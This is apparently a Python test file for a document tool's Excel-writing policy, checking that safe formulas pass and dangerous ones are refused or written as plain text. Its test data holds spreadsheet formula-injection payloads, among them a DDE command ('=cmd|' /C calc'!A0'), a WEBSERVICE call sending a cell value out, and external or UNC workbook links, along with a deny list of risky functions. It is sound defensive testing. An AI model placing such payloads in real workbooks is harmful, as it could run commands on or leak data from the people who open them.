# SPDX-License-Identifier: Apache-2.0
# Copyright (c) 2026 Dmitry Moskvin (VBDUnit)
"""Политика формул в операции записи Excel и штатных инструментах модуля.

> **Оснастка — не образец: тесты не образец, копировать код из tests/ в ядро и модули запрещено.**
"""
import importlib
import io
import unittest
import zipfile
from xml.etree import ElementTree as ET

from tests.stand.documents._support import PDF, XLSX, DocumentsStandCase

SAFE = ('=SUM(B2:B3)', '=IF(AND(A1>0,B1<5),ROUND(A1/B1,2),"нет")', '=_xlfn.XLOOKUP(A1,Лист2!A:A,Лист2!B:B)',
        "='Итоги 2026'!B2*2", '=IF(A1>0,"WEBSERVICE(x) HYPERLINK(y)","")', '=sum(a1:a3)', '=TODAY()-DATE(2026,1,1)')
DANGEROUS = {
    '=WEBSERVICE("https://x/?d="&A1)': 'WEBSERVICE',
    '=HYPERLINK("http://x","клик")': 'HYPERLINK',
    '=INDIRECT("A1")': 'INDIRECT',
    '=SUM(INDIRECT ("A"&B1))': 'INDIRECT',
    '=_xlfn.WEBSERVICE(A1)': 'WEBSERVICE',
    '=[1]Sheet1!A1': '[',
    "='C:\\docs\\[b.xlsx]S'!A1": 'C:',
    "=cmd|' /C calc'!A0": '|',
    '=SUM(http://x)': '://',
    '=INFO("directory")': 'INFO',
    '=IF(A1,"a)': 'quote',
}


def workbook(cell):
    return f'<workbook><sheet name="Л"><md>| a | b |\n|---|---|\n| 1 | {cell} |\n</md></sheet></workbook>'


def cells(data, sheet=1):
    """Read the stored type and value by address, even when both display as '=…'."""
    def text(node):
        return ''.join(t.text or '' for t in node.iterfind('.//{*}t'))

    with zipfile.ZipFile(io.BytesIO(data)) as book:
        strings = 'xl/sharedStrings.xml'
        shared = [text(si) for si in ET.fromstring(book.read(strings))] if strings in book.namelist() else []
        root = ET.fromstring(book.read(f'xl/worksheets/sheet{sheet}.xml'))
    result = {}
    for cell in root.iterfind('.//{*}c'):
        kind = cell.get('t', 'n')
        value = cell.findtext('{*}v')
        if cell.find('{*}f') is not None:
            kind, value = 'f', '=' + cell.findtext('{*}f')
        elif kind == 's':
            value = shared[int(value)]
        elif kind == 'inlineStr':
            kind, value = 's', text(cell.find('{*}is'))
        result[cell.get('r')] = (kind, value)
    return result


MIXED = ('<workbook><sheet name="S"><md>| =1 | a\\|b | \'=3 |</md>'
         '<table><tr><td>=2</td><th>=4</th><td>\'=5</td></tr></table></sheet></workbook>')
COFFEE = ('<workbook><sheet name="Кофейня"><table at="A2">'
          '<tr><th>Напиток</th><th>Цена</th><th>Чашек</th><th>Выручка</th></tr>'
          '<tr><td>Эспрессо</td><td>150</td><td>4</td><td>=B3*C3</td></tr>'
          '<tr><td>Латте</td><td>250</td><td>3</td><td>=B4*C4</td></tr>'
          '<tr><td>Раф</td><td>300</td><td>2</td><td>=B5*C5</td></tr>'
          '<tr><td colspan="2">Всего</td><td>=SUM(C3:C5)</td><td>=SUM(D3:D5)</td></tr>'
          '</table></sheet></workbook>')


class FormulaRulesStand(DocumentsStandCase):
    """Правила модуля без пула: сканер функций и разбор ячеек таблиц книги (сверка с библиотекой)."""

    async def asyncSetUp(self):
        await super().asyncSetUp()
        self.lib = importlib.import_module('modules.documents.lib.microooxml')

    def refusal(self, call, *arguments):
        with self.assertRaises((self.engine.Refusal, self.lib.CellFormulaError)) as caught:
            call(*arguments)
        return caught.exception

    def test_safe_formulas_pass_and_literals_are_data(self):
        for formula in SAFE:
            self.assertIsNone(self.lib.check_cell_formula(formula), formula)

    def test_dangerous_formulas_are_refused_with_the_name(self):
        for formula, name in DANGEROUS.items():
            refusal = self.refusal(self.lib.check_cell_formula, formula)
            shown = ' '.join(str(value) for value in refusal.values.values())
            if name == 'quote':
                self.assertEqual(refusal.key, 'formula_broken', formula)
            else:
                self.assertIn(name.casefold(), shown.casefold(), formula)

    def test_whitelist_is_conscious(self):
        for name in ('WEBSERVICE', 'FILTERXML', 'HYPERLINK', 'INDIRECT', 'OFFSET', 'INFO', 'CELL', 'CALL', 'REGISTER',
                     'EXEC', 'EVALUATE', 'RTD', 'IMAGE', 'LAMBDA', 'LET', 'DDE'):
            self.assertNotIn(name, self.lib.SAFE_FUNCTIONS, name)
        for name in ('SUM', 'AVERAGE', 'COUNTIFS', 'IFERROR', 'ROUNDUP', 'TEXT', 'DATE', 'VLOOKUP', 'XLOOKUP', 'INDEX',
                     'MATCH'):
            self.assertIn(name, self.lib.SAFE_FUNCTIONS, name)

    def test_direct_writers_keep_the_markdown_default_without_enabling_html(self):
        for lib in (self.lib, self.engine.libs()[-1]):
            for options, md, td in (({}, 'f', 's'), ({'formulas': None}, 'f', 's'),
                                    ({'formulas': False}, 's', 's'), ({'formulas': True}, 'f', 'f')):
                with self.subTest(library=lib.__name__, options=options):
                    self.assertEqual(cells(lib.create('xlsx', html=MIXED, **options).bytes), {
                        'A1': (md, '=1'), 'B1': ('s', 'a|b'), 'C1': ('s', '=3'),
                        'A2': (td, '=2'), 'B2': ('s', '=4'), 'C2': ('s', "'=5")})

    def test_string_or_number_cannot_enable_formulas(self):
        for lib in (self.lib, self.engine.libs()[-1]):
            book = lib.create('xlsx', html=MIXED, formulas=False)
            for flag in ('false', 1):
                for method, args, kwargs in (
                        (lib.create, ('xlsx',), {'html': MIXED}),
                        (book.edit.set_cell, ('S', 'A1', '=1'), {}),
                        (book.edit.append_row, ('S', ['=1']), {}),
                        (book.edit.append_sheet, ('New', '<md>| =1 |</md>'), {})):
                    with self.subTest(library=lib.__name__, method=method.__name__, flag=flag):
                        with self.assertRaisesRegex(lib.UnsupportedError, 'boolean'):
                            method(*args, formulas=flag, **kwargs)

    def test_types_are_resolved_after_assembly_before_writing_styles_and_merges(self):
        source = ('<workbook><sheet name="S"><style>E3 { -x-type: text }</style>'
                  '<p>=Outside</p><table at="B3"><tr>'
                  '<td colspan="2" style="color:red"><span>=SU</span><span>M(B4:C4)</span></td>'
                  '<td style="-x-type: text"><b>=</b><i>INDIRECT(A1)</i></td>'
                  '<td>=2</td><td style="-x-type:bool">true</td></tr>'
                  '<tr><td>10</td><td>20</td></tr></table></sheet></workbook>')
        data = self.lib.create('xlsx', html=source, formulas=True).bytes
        values = cells(data)
        self.assertEqual(values['A1'], ('s', '=Outside'))
        self.assertEqual(values['B3'], ('f', '=SUM(B4:C4)'))
        self.assertNotIn('C3', values)
        self.assertEqual(values['D3'], ('s', '=INDIRECT(A1)'))
        self.assertEqual(values['E3'], ('s', '=2'))
        self.assertEqual(values['F3'], ('b', '1'))
        self.assertEqual(values['B4'], ('n', '10'))
        with zipfile.ZipFile(io.BytesIO(data)) as book:
            sheet = ET.fromstring(book.read('xl/worksheets/sheet1.xml'))
            self.assertEqual(sheet.find('.//{*}mergeCell').get('ref'), 'B3:C3')
            self.assertIsNotNone(sheet.find('.//{*}c[@r="B3"]').get('s'))
            self.assertIn(b'FFFF0000', book.read('xl/styles.xml'))


class FormulaToolsStand(DocumentsStandCase):
    async def test_creation_and_conversion_use_the_same_table_policy(self):
        for tool, args in (('create_document', dict(content=MIXED, format='xlsx')),
                           ('convert_document', dict(file_path=(self.chunk(MIXED.encode(), 'text/html', 'html'),),
                                                     to='xlsx'))):
            for mode in (None, 'false', 'true'):
                with self.subTest(tool=tool, mode=mode):
                    options = {} if mode is None else {'formulas': mode}
                    answer = await self.answer(tool, **args, **options)
                    self.assertEqual(answer[-1].type_hint, XLSX, answer)
                    kind = 'f' if mode == 'true' else 's'
                    self.assertEqual(cells(await self.body(answer[-1])), {
                        'A1': (kind, '=1'), 'B1': ('s', 'a|b'), 'C1': ('s', '=3'),
                        'A2': (kind, '=2'), 'B2': ('s', '=4'), 'C2': ('s', "'=5")})

    async def test_coffee_workbook(self):
        expected = {'D3': '=B3*C3', 'D4': '=B4*C4', 'D5': '=B5*C5', 'C6': '=SUM(C3:C5)', 'D6': '=SUM(D3:D5)'}
        for mode, kind in (('false', 's'), ('true', 'f')):
            result = await self.answer('create_document', content=COFFEE, format='xlsx', formulas=mode)
            self.assertEqual(result[-1].type_hint, XLSX, result)
            actual = cells(await self.body(result[-1]))
            self.assertEqual({ref: actual[ref] for ref in expected}, {ref: (kind, v) for ref, v in expected.items()})
            self.assertEqual(sum(t == 'f' for t, _ in actual.values()), 5 if kind == 'f' else 0)

    async def test_unsafe_html_values_are_literal_or_rejected_at_the_real_address(self):
        for markup, value, reason in (('<span>=IND</span>IRECT(A1)', '=INDIRECT(A1)', 'INDIRECT'),
                                      ('=[1]Sheet1!A1', '=[1]Sheet1!A1', '[1]'),
                                      ("=cmd|' /C calc'!A0", "=cmd|' /C calc'!A0", 'DDE')):
            fragment = f'<table at="D7"><tr><td>{markup}</td></tr></table>'
            source = f'<workbook><sheet name="S">{fragment}</sheet></workbook>'
            for options in ({}, {'formulas': 'false'}):
                made = await self.answer('create_document', content=source, format='xlsx', **options)
                self.assertEqual(cells(await self.body(made[-1]))['D7'], ('s', value))
            for tool, args in (('create_document', dict(content=source, format='xlsx')),
                               ('convert_document', dict(file_path=(self.chunk(source.encode(), 'text/html', 'html'),),
                                                         to='xlsx')),
                               ('edit_document', dict(file_path=(self.xlsx(),), at='add-sheet:New', content=fragment))):
                with self.subTest(tool=tool, reason=reason):
                    refused = await self.text(tool, **args, formulas='true')
                    self.assertIn('D7', refused)
                    self.assertIn(reason, refused)

    async def test_adding_a_sheet_requires_permission_for_both_syntaxes(self):
        source = self.xlsx()
        fragment = ('<table at="C4"><tr><td>=1+2</td><td style="-x-type:text">=3</td></tr></table>'
                    '<md at="A5">| =C4 | \'=C4 |</md>')
        args = dict(file_path=(source,), at='add-sheet:New', content=fragment)
        for options in ({}, {'formulas': 'false'}):
            refused = await self.text('edit_document', **args, **options)
            self.assertIn('C4:', refused)
            self.assertIn('formulas=true', refused)
        made = await self.answer('edit_document', **args, formulas='true')
        self.assertEqual(cells(await self.body(made[-1]), 2), {
            'C4': ('f', '=1+2'), 'D4': ('s', '=3'), 'A5': ('f', '=C4'), 'B5': ('s', '=C4')})

    async def book(self, cell, **arguments):
        made = await self.answer('create_document', content=workbook(cell), format='xlsx', **arguments)
        self.assertEqual(made[0].type_hint, XLSX, getattr(made[0], 'text', None))
        return cells(await self.body(made[0]))

    async def test_without_mode_a_formula_is_written_as_text(self):
        sheet = await self.book('=SUM(A1:A3)')
        self.assertEqual(sheet['B2'], ('s', '=SUM(A1:A3)'))

    async def test_with_mode_a_safe_formula_is_a_formula(self):
        for value in ('=SUM(A1:A3)', '=IF(A1>0,"HYPERLINK(x)","")'):
            sheet = await self.book(value, formulas='true')
            self.assertEqual(sheet['B2'], ('f', value))

    async def test_with_mode_a_dangerous_formula_is_refused(self):
        for cell, name in (('=WEBSERVICE("https://x/?d="&A1)', 'WEBSERVICE'), ('=HYPERLINK("http://x")', 'HYPERLINK'),
                           ('=INDIRECT("A1")', 'INDIRECT'), ('=[1]Sheet1!A1', '['),
                           ("='\\\\host\\share\\[b.xlsx]S'!A1", 'host')):
            answer = await self.answer('create_document', content=workbook(cell), format='xlsx', formulas='true')
            self.assertEqual(len(answer), 1, cell)
            self.assertFalse(hasattr(answer[0], 'try_read'), f'{cell}: книга собрана')
            self.assertIn(name, answer[0].text, cell)

    async def test_convert_to_xlsx_follows_the_same_rules(self):
        source = self.chunk(workbook('=WEBSERVICE(A1)').encode(), 'text/html', 'html')
        self.assertIn('WEBSERVICE', await self.text('convert_document', file_path=(source,), to='xlsx',
                                                    formulas='true'))
        made = await self.answer('convert_document', file_path=(source,), to='xlsx')
        self.assertEqual(cells(await self.body(made[0]))['B2'], ('s', '=WEBSERVICE(A1)'))

    async def test_edit_cell_formula_needs_the_mode(self):
        refused = await self.text('edit_document', file_path=(self.xlsx(),), at='B2', content='=SUM(B1:B1)')
        self.assertIn('formulas=true', refused)
        made = await self.answer('edit_document', file_path=(self.xlsx(),), at='B2', content='=SUM(B1:B1)',
                                 formulas='true')
        book = [chunk for chunk in made if chunk.type_hint == XLSX][0]
        self.assertEqual(cells(await self.body(book))['B2'], ('f', '=SUM(B1:B1)'))
        refused = await self.text('edit_document', file_path=(self.xlsx(),), at='append',
                                  content='1;=WEBSERVICE("http://x")', formulas='true')
        self.assertIn('WEBSERVICE', refused)


class SplitLimitStand(DocumentsStandCase):
    async def test_split_over_the_limit_is_refused(self):
        from modules.documents import state
        limit = state.SETTINGS.pdf.split_max_parts
        one = await self.body(self.pdf('# Страница\n\nтекст'))
        many = self.chunk(self.engine.merge_pdf([(one, '')] * (limit + 1)), PDF, 'pdf')
        answer = await self.answer('split_pdf', file_path=(many,))
        self.assertEqual(len(answer), 1)
        self.assertFalse(hasattr(answer[0], 'try_read'))
        self.assertIn(str(limit + 1), answer[0].text)
        self.assertIn('pages', answer[0].text)
        self.assertIn(str(limit), await self.text('split_pdf', file_path=(many,), pages=';'.join(['1'] * (limit + 1))))
        parts = await self.answer('split_pdf', file_path=(many,), pages=f'1-{limit}; {limit + 1}')
        self.assertEqual([part.type_hint for part in parts], [PDF, PDF])


if __name__ == '__main__':
    unittest.main()
